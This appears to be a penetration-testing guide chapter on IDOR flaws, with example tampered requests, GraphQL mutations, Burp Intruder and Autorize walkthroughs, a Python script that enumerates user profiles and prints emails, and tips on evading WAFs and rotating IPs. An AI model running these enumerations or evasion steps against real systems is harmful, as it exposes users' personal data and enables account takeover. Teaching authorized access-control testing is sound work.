# Insecure Direct Object References (IDOR)

> **OWASP Mapping:** WSTG-ATHZ-01 — Testing for Insecure Direct Object References
> **OWASP Top 10:** A01:2021 — Broken Access Control
> **CWE:** CWE-639 — Authorization Bypass Through User-Controlled Key
> **Detection Risk:** Medium
> **Impact Risk:** High

---

## Strategic Overview

Insecure Direct Object References (IDOR) occur when an application exposes internal object references (database IDs, filenames, keys) in user-controllable parameters without verifying whether the requesting user is authorized to access the referenced object. IDOR consistently ranks as the most commonly discovered access control vulnerability in web applications, largely because developers tend to implement authentication but neglect object-level authorization.

The core issue is straightforward: the application trusts the user-supplied identifier without checking ownership or permission. An attacker who changes `invoice_id=1001` to `invoice_id=1002` can access another user's invoice if no authorization check exists on the server side.

IDOR vulnerabilities are dangerous because they are trivially exploitable, often automatable, and can lead to mass data exposure. Bug bounty platforms report IDOR as the single most submitted vulnerability class year after year.

### Why IDOR Is So Prevalent

- Developers assume obscurity of IDs provides security
- Authorization checks are applied inconsistently across endpoints
- API-first architectures expose more object references than traditional web apps
- Microservices may trust internal calls without re-validating authorization
- Frontend frameworks handle routing, creating a false sense of access control

---

## Technical Deep-Dive

### Numeric ID Enumeration

The simplest and most common form. Sequential integer IDs are trivially enumerable.

**Example — URL Path Parameter:**
```
GET /api/orders/10451 HTTP/1.1
Authorization: Bearer eyJ...user_a_token
```

Change `10451` to `10452` through `10500` and observe responses. A 200 OK with another user's order data confirms IDOR.

**Example — Query Parameter:**
```
GET /account/settings?user_id=4821
```

Increment or decrement `user_id` values. Even if the application returns a 403 for some, test a wide range — authorization may be inconsistent.

**Burp Intruder Setup for Numeric Enumeration:**
1. Capture the request in Proxy, send to Intruder
2. Mark the numeric ID as the payload position
3. Payload type: Numbers — set range (e.g., 1 to 10000, step 1)
4. Under Options, configure Grep-Match rules to flag responses containing sensitive fields (e.g., `email`, `ssn`, `address`)
5. Sort results by status code and response length to identify successful access

### UUID/GUID IDOR

A common misconception is that UUIDs prevent IDOR. They do not — they merely increase the ID space. UUIDs can still be exploited in several scenarios:

**UUID v1 is time-based and partially predictable.** The timestamp and MAC address components can be extracted and used to predict adjacent UUIDs generated around the same time.

```python
import uuid

# UUID v1 leaks creation timestamp
u = uuid.UUID('6ba7b810-9dad-11d1-80b4-00c04fd430c8')
print(f"Timestamp: {u.time}")
print(f"Node (MAC): {u.node:012x}")
```

**Leaked UUIDs in responses.** Applications frequently leak UUIDs belonging to other users in:
- API listing endpoints that include user IDs in response bodies
- WebSocket messages broadcasting to shared channels
- Error messages and stack traces
- Invitation/sharing features that expose recipient IDs
- Export files (CSV, PDF) containing references to other objects

**Testing approach:** Search every API response for UUID patterns. Collect UUIDs from listing endpoints, then use them against detail/edit/delete endpoints for other objects.

### IDOR in Different Contexts

**POST Body:**
```json
POST /api/profile/update
Content-Type: application/json

{
  "user_id": "4821",
  "email": "attacker@evil.com"
}
```

Change `user_id` to a victim's ID. The server may update the victim's email if it trusts the body parameter over the session.

**HTTP Headers:**
Some applications use custom headers for tenant or user context:
```
GET /api/dashboard
X-User-Id: 4821
X-Tenant-Id: acme-corp
```

Manipulate these headers to access other users' or tenants' data.

**JSON Nested Objects:**
```json
{
  "action": "download",
  "document": {
    "owner_id": "4821",
    "doc_id": "report-q4-2025"
  }
}
```

**XML Payloads (SOAP/Legacy):**
```xml
<GetInvoice>
  <CustomerId>4821</CustomerId>
  <InvoiceId>INV-2025-0042</InvoiceId>
</GetInvoice>
```

### IDOR in File Access

File download and upload endpoints are frequent IDOR targets.

**Document download:**
```
GET /download?file=user_4821/invoice_march.pdf
```
Change to `user_4822/invoice_march.pdf`. Also test path traversal variants: `../user_4822/invoice_march.pdf`.

**Profile pictures:**
```
GET /avatars/4821.jpg
```
Enumerate to discover other users' profile images, potentially leaking identity information.

**Uploaded file references:**
```
GET /api/attachments/a3f8b2c1-ticket-screenshot.png
```
If filenames follow patterns (ticket IDs, timestamps), predict and access others.

### IDOR in API Endpoints

REST APIs are particularly susceptible because they often expose resource identifiers directly in URLs.

```
GET    /api/users/123/profile          # Read another user's profile
PUT    /api/users/123/settings         # Modify another user's settings
DELETE /api/users/123/payment-methods  # Delete another user's payment method
GET    /api/organizations/5/members    # List members of another org
```

**Test all HTTP methods.** An endpoint may enforce authorization on GET but not on PUT or DELETE.

```
GET /api/orders/999 → 403 Forbidden
PUT /api/orders/999 → 200 OK (authorization only checked for reads)
```

### Chaining IDOR with Information Disclosure

IDOR becomes critical when chained with other findings:

1. **IDOR + Email Change = Account Takeover:** Access victim's profile via IDOR, change their email, trigger password reset to attacker's email.
2. **IDOR + PII Exposure = Identity Theft:** Enumerate user profiles to harvest names, addresses, SSNs, financial data.
3. **IDOR + File Upload = Code Execution:** Upload a malicious file to another user's storage, then trigger execution in their context.
4. **Information Disclosure → IDOR:** A user listing endpoint leaks IDs, which are then used to access restricted detail endpoints.

### Encoded and Hashed Reference Testing

**Base64-encoded IDs:**
```
GET /api/resource/eyJ1c2VyX2lkIjogNDgyMX0=
```
Decode: `{"user_id": 4821}`. Encode a modified payload: `{"user_id": 4822}` → `eyJ1c2VyX2lkIjogNDgyMn0=`.

**MD5-hashed IDs:**
If the application uses `MD5(user_id)` as the reference:
```
GET /api/data/d41d8cd98f00b204e9800998ecf8427e
```
Precompute MD5 hashes of sequential IDs and test each.

**Burp approach:** Use Intruder with a Payload Processing rule to Base64-encode or hash each payload before insertion.

### GraphQL IDOR

GraphQL introduces unique IDOR vectors through its query structure.

**Node queries:**
```graphql
query {
  node(id: "VXNlcjoxMjM=") {
    ... on User {
      email
      phone
      address
    }
  }
}
```
The `id` field is typically a Base64-encoded type and ID (e.g., `User:123`). Decode, modify the numeric portion, re-encode.

**Mutations with object IDs:**
```graphql
mutation {
  updateProfile(input: {
    userId: "456"
    bio: "Hacked"
  }) {
    success
  }
}
```

**Introspection-assisted IDOR:** Use GraphQL introspection to identify all queries and mutations that accept ID arguments, then test each systematically.

### Autorize Extension — Setup Walkthrough

Autorize is the primary Burp Suite extension for automated IDOR and access control testing.

**Installation:**
1. Burp Suite → Extender → BApp Store → Search "Autorize" → Install
2. The Autorize tab appears in the main Burp window

**Configuration:**
1. Log in as User A (higher privilege or target user) in the main browser
2. Log in as User B (lower privilege or attacker) in a second browser/incognito
3. In Autorize tab, paste User B's session cookie (or Authorization header) in the "Cookie/Header to replace" field
4. Example: `Cookie: session=attacker_session_token_here`

**Setting Scope:**
1. Under "Interception Filters," add the target domain to scope
2. Optionally filter by URL patterns (e.g., only `/api/` paths)
3. Exclude static resources, logout endpoints, and CSRF token requests

**Running the Test:**
1. Click "Autorize is turned off" to enable it
2. Browse the application as User A, performing all actions
3. Autorize automatically replays each request with User B's cookie
4. Results display three columns:
   - **Original** — Response as User A
   - **Modified** — Response with User B's cookie
   - **Unauthenticated** — Response with no cookie

**Interpreting Results:**
- **Red (Bypassed):** Modified response matches original — IDOR confirmed
- **Green (Enforced):** Modified response is 401/403 — authorization working
- **Yellow/Orange:** Inconclusive — manual review needed
- Compare response lengths: if the modified response length matches the original, likely a bypass

**Handling JWT:**
If the application uses JWTs instead of cookies, paste the full `Authorization: Bearer <token>` header in the replacement field.

### Custom Scripting for IDOR Detection

```python
import requests

base_url = "https://target.com/api/users/{}/profile"
attacker_token = "Bearer eyJ...attacker_token"
headers = {"Authorization": attacker_token}

for user_id in range(1, 10001):
    resp = requests.get(base_url.format(user_id), headers=headers)
    if resp.status_code == 200:
        data = resp.json()
        print(f"[IDOR] User {user_id}: {data.get('email', 'N/A')}")
```

---

## Detection & Mitigation Awareness

### What Defenders Implement

- **Object-level authorization checks:** Every request to access a resource verifies the requesting user's permission against that specific object.
- **Indirect references:** Mapping internal IDs to per-session random tokens (e.g., index 0, 1, 2 mapped server-side to real IDs).
- **UUID v4 for identifiers:** Random UUIDs that cannot be predicted (but still require authorization checks).
- **Rate limiting on enumeration-prone endpoints.**
- **Logging and alerting on sequential access patterns.**

### Testing Considerations

- Detection risk is Medium because sequential ID access can trigger anomaly detection and rate limits.
- Use realistic timing between requests to avoid triggering WAF rules.
- Test during periods of normal application activity to blend in.
- Rotate source IPs when testing at scale.
- Always document the minimum viable proof — access one other user's data, do not enumerate the entire database.

---

## Cross-References

- [Session Management Testing](../04-authentication-attacks/session-management.md) — Session tokens that may be used in IDOR chains
- [REST API Testing](../09-api-and-modern-stack/rest-api-testing.md) — API-specific IDOR vectors and testing methodology
- [Privilege Escalation](privilege-escalation.md) — Vertical escalation via object reference manipulation
- [Horizontal Access Control](horizontal-access-control.md) — Related horizontal access control testing methodology
- [RBAC Testing](rbac-testing.md) — Systematic role-based authorization testing

---

## References

- OWASP WSTG — Testing for Insecure Direct Object References (WSTG-ATHZ-01)
- OWASP Top 10 2021 — A01: Broken Access Control
- CWE-639: Authorization Bypass Through User-Controlled Key
- PortSwigger Web Security Academy — Insecure Direct Object References
- Autorize Burp Extension — https://github.com/PortSwigger/autorize
- OWASP API Security Top 10 — API1: Broken Object Level Authorization
